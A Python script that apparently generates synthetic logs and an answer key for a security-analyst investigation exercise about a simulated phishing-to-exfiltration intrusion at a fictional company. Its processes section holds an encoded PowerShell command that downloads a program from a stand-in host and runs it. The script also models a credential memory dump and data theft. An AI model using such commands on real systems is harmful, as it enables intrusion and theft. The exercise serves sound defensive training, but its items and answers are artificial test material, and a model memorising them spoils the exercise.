import base64, csv, os, random, sys
from datetime import datetime, timedelta
out = sys.argv[1]; os.makedirs(out, exist_ok=True); os.chdir(out)
R = random.SystemRandom(); day = datetime(2027, 10, 5)
at = lambda s: (day + timedelta(seconds=int(s))).strftime("%Y-%m-%dT%H:%M:%SZ")
def save(name, head, rows):
    with open(name + ".csv", "w", newline="") as f: w = csv.writer(f, lineterminator="\n"); w.writerow(head.split(",")); w.writerows([at(r[0]), *r[1:]] for r in sorted(rows, key=lambda r: int(r[0])))
work = lambda: R.triangular(7 * 3600, 18 * 3600, 10 * 3600)
H = 3600

# The company: 24 people with a computer each, five servers, and two people who look after them with a second account
people = "alba boris carla dario elena fabio greta henry irina jonas karim lucia marco nadia oscar petra quino rocio simon tania ursul vicky walid yara".split()
R.shuffle(people); pc = {p: f"pc-{i:02d}" for i, p in enumerate(people, 1)}
servers = ["dc-1", "files-1", "files-2", "print-1", "app-1"]; machines = [*pc.values(), *servers, "scan-1"]
ip = {m: f"10.40.{1 if m[:2] == 'pc' else 2}.{n}" for m, n in zip(machines, R.sample(range(10, 240), len(machines)))}
victim, other, it1, it2, *rest = people; adm, adm2 = "adm-" + it1, "adm-" + it2
jobs = ["tickets", "accounts", "crew", "repairs", "sales"]
with open("machines.csv", "w", newline="") as f:
    w = csv.writer(f, lineterminator="\n"); w.writerow(["host", "address", "owner", "job"])
    for p in people: w.writerow([pc[p], ip[pc[p]], p, "systems" if p in (it1, it2) else R.choice(jobs)])
    for m, j in zip(servers, ["accounts of everybody", "shared folders", "shared folders", "printers", "program of the tickets"]): w.writerow([m, ip[m], "systems", j])
    w.writerow(["scan-1", ip["scan-1"], "systems", "looks for old versions"])
scan0, scan1, up0, up1 = 10 * H, 12 * H, 13 * H, 14 * H
updated = R.sample(["dc-1", "app-1", "print-1"], 2)
save("changes", "time,end,host,account,what", [(scan0, at(scan1), "scan-1", "svc-scan", "monthly look at all the machines"), *[(up0, at(up1), m, "svc-update", "new version of the monitoring service") for m in updated]])

# The road of the attack
word = lambda: "-".join(R.sample(["cold", "blue", "north", "paper", "quiet", "river", "amber", "stone"], 2)) + ".example"
c2 = word(); drop = word()
while drop == c2: drop = word()
good = "marlin-parts.example"; bad = R.choice(["marlin-part.example", "marlin-parts-invoices.example", "marlinparts.example", "mar1in-parts.example"])
t_mail = R.randint(8 * H + 1800, 9 * H + 900); t_open = t_mail + R.randint(1500, 3000); number = R.randint(4000, 9000); doc = f"Invoice_{number}.docm"
prog = R.choice(["updhost.exe", "syncmon.exe", "winfont.exe"]); home = rf"C:\Users\{victim}\AppData\Roaming\{prog}"
one, two = R.sample(["files-1", "files-2", "print-1", "app-1"], 2)
if two[:5] != "files": two = R.choice([f for f in ("files-1", "files-2") if f != one])
t_dump = t_open + R.randint(4000, 6000); t_one = t_dump + R.randint(1800, 3000); t_two = t_one + R.randint(1500, 2700); t_zip = t_two + R.randint(1200, 2400); t_out = t_zip + R.randint(1300, 2600); t_wipe = t_out + R.randint(2400, 3300)

# Mail
M = [(work(), f"{R.choice(['news', 'orders', 'hello'])}@{R.choice(['ropes.example', 'paint.example', 'port.example'])}", R.choice(people), R.choice(["October offers", "Your order", "Timetable"]), "", "pass", "delivered") for _ in range(140)]
M += [(work(), f"{R.choice(people)}@bluequay.example", R.choice(people), R.choice(["Lunch?", "The crew of Friday", "Notes"]), R.choice(["", "", "notes.docx"]), "pass", "delivered") for _ in range(160)]
M += [(work(), f"accounts@{good}", R.choice(people), f"Invoice {R.randint(1000, 3999)}", f"Invoice_{R.randint(1000, 3999)}.pdf", "pass", "delivered") for _ in range(9)]
got_it = [victim, *R.sample(rest, R.randint(4, 7))]; R.shuffle(got_it)
M += [(t_mail + 2 * i, f"accounts@{bad}", p, f"Invoice {number}, second notice", doc, "pass", "quarantined" if p != victim and i % 3 == 0 else "delivered") for i, p in enumerate(got_it)]
M += [(work(), "win@prizes.example", R.choice(people), "You have won", "prize.zip", "fail", "quarantined") for _ in range(12)]
save("mail", "time,sender,recipient,subject,attachment,spf,result", M)

# Sign-ins. Type 2 is at the keyboard, 3 through the network, 10 a remote desktop
S = []
for p in people:
    S += [(R.randint(7 * H, 9 * H - 1800), pc[p], p, ip[pc[p]], 2, "success") for _ in range(1)]
    S += [(work(), R.choice(["files-1", "files-2", "app-1", "print-1"]), p, ip[pc[p]], 3, "success") for _ in range(R.randint(9, 16))]
    S += [(work(), pc[p], p, ip[pc[p]], 2, "failure") for _ in range(R.randint(0, 3))]
tired = [(R.randint(8 * H, 15 * H), p) for p in R.sample(rest, 5)]
S += [(t + 12 * i, pc[p], p, ip[pc[p]], 2, "failure") for t, p in tired for i in range(5)] + [(t + 90, pc[p], p, ip[pc[p]], 2, "success") for t, p in tired]
for a, p in ((adm, it1), (adm2, it2)):
    S += [(work(), m, a, ip[pc[p]], R.choice([3, 10]), "success") for m in servers for _ in range(R.randint(2, 4))]
S += [(t_open - R.randint(900, 1400) , pc[victim], adm, ip[pc[it1]], 10, "success"), (t_open + 1200, pc[R.choice(rest)], adm2, ip[pc[it2]], 10, "success")]
S += [(t_one, one, adm, ip[pc[victim]], 3, "success"), (t_two, two, adm, ip[one], 3, "success"), (t_one - 200, "dc-1", adm, ip[pc[victim]], 3, "failure")]
S += [(scan0 + 60 + i * 40, m, "svc-scan", ip["scan-1"], 3, "success") for i, m in enumerate(machines[:-1])]
S += [(up0 + 100, m, "svc-update", ip["app-1"], 3, "success") for m in updated]
save("signins", "time,host,user,source,type,result", S)

# Programs
enc = lambda text: "powershell.exe -nop -w hidden -enc " + base64.b64encode(text.encode("utf-16-le")).decode()
care = "powershell.exe -enc " + base64.b64encode("Get-Service | Where-Object Status -eq 'Stopped'".encode("utf-16-le")).decode()
normal = [("explorer.exe", "outlook.exe", "outlook.exe"), ("explorer.exe", "chrome.exe", "chrome.exe"), ("explorer.exe", "excel.exe", "excel.exe crew.xlsx"), ("explorer.exe", "winword.exe", "winword.exe notes.docx"), ("outlook.exe", "winword.exe", "winword.exe notes.docx"), ("winword.exe", "splwow64.exe", "splwow64.exe 8192"), ("services.exe", "svchost.exe", "svchost.exe -k netsvcs")]
P = [(work(), pc[p], p, *R.choice(normal)) for p in people for _ in range(R.randint(14, 24))]
P += [(R.randint(7, 17) * H + R.randint(0, 900), m, "SYSTEM", "services.exe", "powershell.exe", care) for m in machines[:-1] for _ in range(R.randint(1, 3))]
P += [(work(), pc[p], p, "explorer.exe", "powershell.exe", "powershell.exe") for p in (it1, it2) for _ in range(4)]
P += [(t_open + 1500 + i * 700, pc[p], p, "outlook.exe", "winword.exe", f"winword.exe {doc}") for i, p in enumerate([p for i, p in enumerate(got_it) if p != victim and i % 3][:1])]
P += [(t_open, pc[victim], victim, "outlook.exe", "winword.exe", f"winword.exe {doc}"),
      (t_open + 14, pc[victim], victim, "winword.exe", "powershell.exe", enc(f"Invoke-WebRequest http://{c2}/logo.png -OutFile $env:APPDATA\\{prog}; Start-Process $env:APPDATA\\{prog}")),
      (t_open + 21, pc[victim], victim, "powershell.exe", prog, home),
      (t_open + 300, pc[victim], victim, prog, "whoami.exe", "whoami.exe /groups"), (t_open + 340, pc[victim], victim, prog, "net.exe", "net.exe group \"Domain Admins\" /domain"),
      (t_one + 30, one, "SYSTEM", "services.exe", "cmd.exe", "cmd.exe /c hostname"), (t_two + 40, two, "SYSTEM", "services.exe", "cmd.exe", "cmd.exe /c dir D:\\Shares")]
folders = ["Crew passports", "Accounts 2026", "Customers", "Contracts", "Salaries"]; folder = R.choice(folders); pack = rf"C:\Users\Public\{R.choice(['fonts', 'temp', 'logs'])}.7z"
P += [(t_zip, two, "SYSTEM", "cmd.exe", "7z.exe", rf'7z.exe a -p******** {pack} "D:\Shares\{folder}"')]
P += [(18 * H + 1800 + i * 600, f, "svc-backup", "backup.exe", "7z.exe", rf'7z.exe a D:\Backup\night.7z "D:\Shares\{x}"') for f in ("files-1", "files-2") for i, x in enumerate(folders)]
P += [(10 * H + 1500, pc[other], other, "explorer.exe", "netscan.exe", r"E:\tools\netscan.exe")]
save("processes", "time,host,user,parent,program,command", P)

# What a machine writes about itself: 4698 a task, 7045 a service, 1102 the record was erased
task, *names = R.sample(["Office Font Update", "Browser Sync Check", "Printer Status Report", "Display Driver Check"], 4)
E = [(work(), R.choice(list(pc.values())), 4698, "SYSTEM", n, rf"C:\Program Files\{n.split()[0]}\check.exe") for n in names for _ in range(5)]
E += [(t_open + R.randint(500, 900), pc[victim], 4698, victim, task, home)]
E += [(up0 + 300 + 60 * i, m, 7045, "svc-update", "Monitoring Agent", r"C:\Program Files\Monitoring\agent.exe") for i, m in enumerate(updated)]
E += [(t_one + 25, one, 7045, adm, "WinRemoteHelper", rf"C:\Windows\{prog}"), (t_two + 35, two, 7045, adm, "WinRemoteHelper", rf"C:\Windows\{prog}"), (t_wipe, one, 1102, adm, "Security", "")]
save("system", "time,host,event,user,name,command", E)

# Files that appear
F = [(work(), pc[p], p, R.choice(["winword.exe", "excel.exe"]), rf"C:\Users\{p}\Documents\{R.choice(['notes', 'crew', 'list'])}{R.randint(1, 99)}.docx") for p in people for _ in range(6)]
F += [(t_open + 19, pc[victim], victim, "powershell.exe", home), (t_dump, pc[victim], "SYSTEM", prog, r"C:\Windows\Temp\lsass.dmp"), (t_one + 20, one, adm, "System", rf"C:\Windows\{prog}"), (t_two + 30, two, adm, "System", rf"C:\Windows\{prog}"), (t_zip + 200, two, "SYSTEM", "7z.exe", pack)]
save("files", "time,host,user,program,path", F)

# What goes out, in bytes. And the knocks of the two that look at the network
sites = ["mail.bluequay.example", "search.example", "maps.example", "news.example"]
N = [(work(), pc[p], "chrome.exe", R.choice(sites), 443, R.randint(2_000, 900_000)) for p in people for _ in range(R.randint(18, 30))]
N += [(t_open + 60 + i * 300 + R.randint(-9, 9), pc[victim], prog, c2, 443, R.randint(900, 1400)) for i in range(70)]
N += [(18 * H + i * 1200, f, "backup.exe", "backup.bluequay.example", 443, R.randint(200, 500) * 1_000_000) for f in ("files-1", "files-2") for i in range(4)]
parts = [R.randint(18, 47) for _ in range(R.randint(9, 14))]; N += [(t_out + i * 95, two, prog, drop, 443, n * 1_000_000) for i, n in enumerate(parts)]
N += [(t_open + 7000, pc[R.choice(rest)], "chrome.exe", "video.example", 443, R.randint(300, 420) * 1_000_000)]
N += [(scan0 + 60 + i * 40, "scan-1", "scanner.exe", ip[m], R.choice([22, 80, 443, 445]), 120) for i, m in enumerate(machines[:-1])]
N += [(10 * H + 1560 + i * 3, pc[other], "netscan.exe", ip[m], 445, 60) for i, m in enumerate(machines[:-1])]
save("network", "time,host,program,destination,port,bytes", N)

# The queue. The planned work explains some of it, and only some
scans = R.randint(5, 9)
A = [(scan0 + 100 + i * 700 + R.randint(0, 200), "Many machines in little time", "medium", "scan-1", "svc-scan") for i in range(scans)]
A += [(up0 + 310 + 60 * i, "New service on a server", "medium", m, "svc-update") for i, m in enumerate(updated)]
A += [(10 * H + 1620, "Many machines in little time", "medium", pc[other], other), (t_open + 16, "PowerShell with hidden text", "low", pc[victim], victim), (t_dump + 5, "File with a copy of the memory", "high", pc[victim], "SYSTEM"),
      (t_one + 28, "New service on a server", "medium", one, adm), (t_two + 38, "New service on a server", "medium", two, adm), (t_out + 900, "A lot of data goes out", "medium", two, "SYSTEM"), (t_wipe + 3, "The record was erased", "high", one, adm)]
A += [(x[0] + 2, "PowerShell with hidden text", "low", x[1], "SYSTEM") for x in R.sample([x for x in P if x[5] == care], R.randint(9, 13))]
A += [(t + 60, "Several wrong passwords", "low", pc[p], p) for t, p in tired]
A += [(18 * H + 900, "A lot of data goes out", "medium", f, "svc-backup") for f in ("files-1", "files-2")]
A = [(t, f"A-{i:02d}", *x) for i, (t, *x) in enumerate(sorted(A), 1)]
save("alerts", "time,id,rule,severity,host,user", A)

with open("README.txt", "w") as f: f.write("""Blue Quay, a small company of ferries. Tuesday 5 October 2027, one whole day. All the times are UTC.
The records were sent to another machine at the moment, so what is erased on one of them is still here.

  alerts.csv      the queue that waits for you
  changes.csv     the work that was planned and approved for today (from, until, where, which account)
  machines.csv    each machine, its address, whose it is and what it is for
  mail.csv        the messages that arrived
  signins.csv     who logs in, on which machine, and from which address.
                  type 2 = at the keyboard   3 = through the network   10 = remote desktop
  processes.csv   the programs that start, with their parent
  system.csv      4698 = new task   7045 = new service   1102 = somebody erased the record
  files.csv       files that appear, and the program that wrote them
  network.csv     what goes out: which program, where to, and how many bytes

spl and kql ask all of them. When a text is too long for the table:  kql --csv 'QUESTION'
The people of systems have two accounts: theirs, and another one that begins with adm-.
""")
ans = dict(planned=scans + len(updated), other=other, domain=bad, opened=victim, download=c2, task=task, account=adm, hop=two, erased=one, folder=folder, mega=sum(parts), leaves=at(t_out)[11:19])
for a, b in ans.items(): print(f"{a}={b}")
